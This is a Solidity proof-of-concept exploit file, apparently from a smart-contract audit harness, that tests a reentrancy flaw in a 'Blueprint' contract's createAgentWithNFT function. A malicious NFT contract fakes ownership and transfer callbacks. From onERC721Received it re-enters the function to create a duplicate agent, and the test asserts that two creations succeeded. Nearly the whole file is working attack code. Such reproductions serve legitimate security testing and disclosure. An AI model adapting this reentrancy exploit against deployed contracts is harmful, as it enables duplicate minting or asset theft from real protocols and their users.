// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintAgent_9112_L07_r1 {
    function createAgentWithNFT(
        bytes32 projectId,
        string calldata base64Proposal,
        address privateWorkerAddress,
        string calldata serverURL,
        uint256 tokenId
    ) external returns (bytes32);
}

interface IERC721ReceiverMinimal_9112_L07_r1 {
    function onERC721Received(address operator, address from, uint256 tokenId, bytes calldata data)
        external
        returns (bytes4);
}

contract ReentrantNFT_9112_L07_r1 {
    IBlueprintAgent_9112_L07_r1 public blueprint;
    bytes32 public projectId2;
    bool public reentered;
    uint256 public created;

    constructor(address _blueprint) {
        blueprint = IBlueprintAgent_9112_L07_r1(_blueprint);
    }

    function ownerOf(uint256) external view returns (address) {
        return address(this);
    }

    function safeTransferFrom(address, address to, uint256 tokenId) external {
        if (to.code.length > 0) {
            IERC721ReceiverMinimal_9112_L07_r1(to).onERC721Received(address(this), address(this), tokenId, "");
        }
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (!reentered) {
            reentered = true;
            created++;
            blueprint.createAgentWithNFT(projectId2, "proposal2", address(0), "https://x", 1);
        }
        return this.onERC721Received.selector;
    }

    function attack(bytes32 projectId, bytes32 _projectId2) external {
        projectId2 = _projectId2;
        created++;
        blueprint.createAgentWithNFT(projectId, "proposal", address(0), "https://x", 1);
    }
}

contract Exploit_9112_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        ReentrantNFT_9112_L07_r1 nft = new ReentrantNFT_9112_L07_r1(address(blueprint));
        _attacker(address(nft));
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.setNFTContractAddress(address(nft));
        nft.attack(bytes32(uint256(0x1111)), bytes32(uint256(0x2222)));

        assertEq(nft.created(), 2, "no reentrancy duplicate");
    }
}
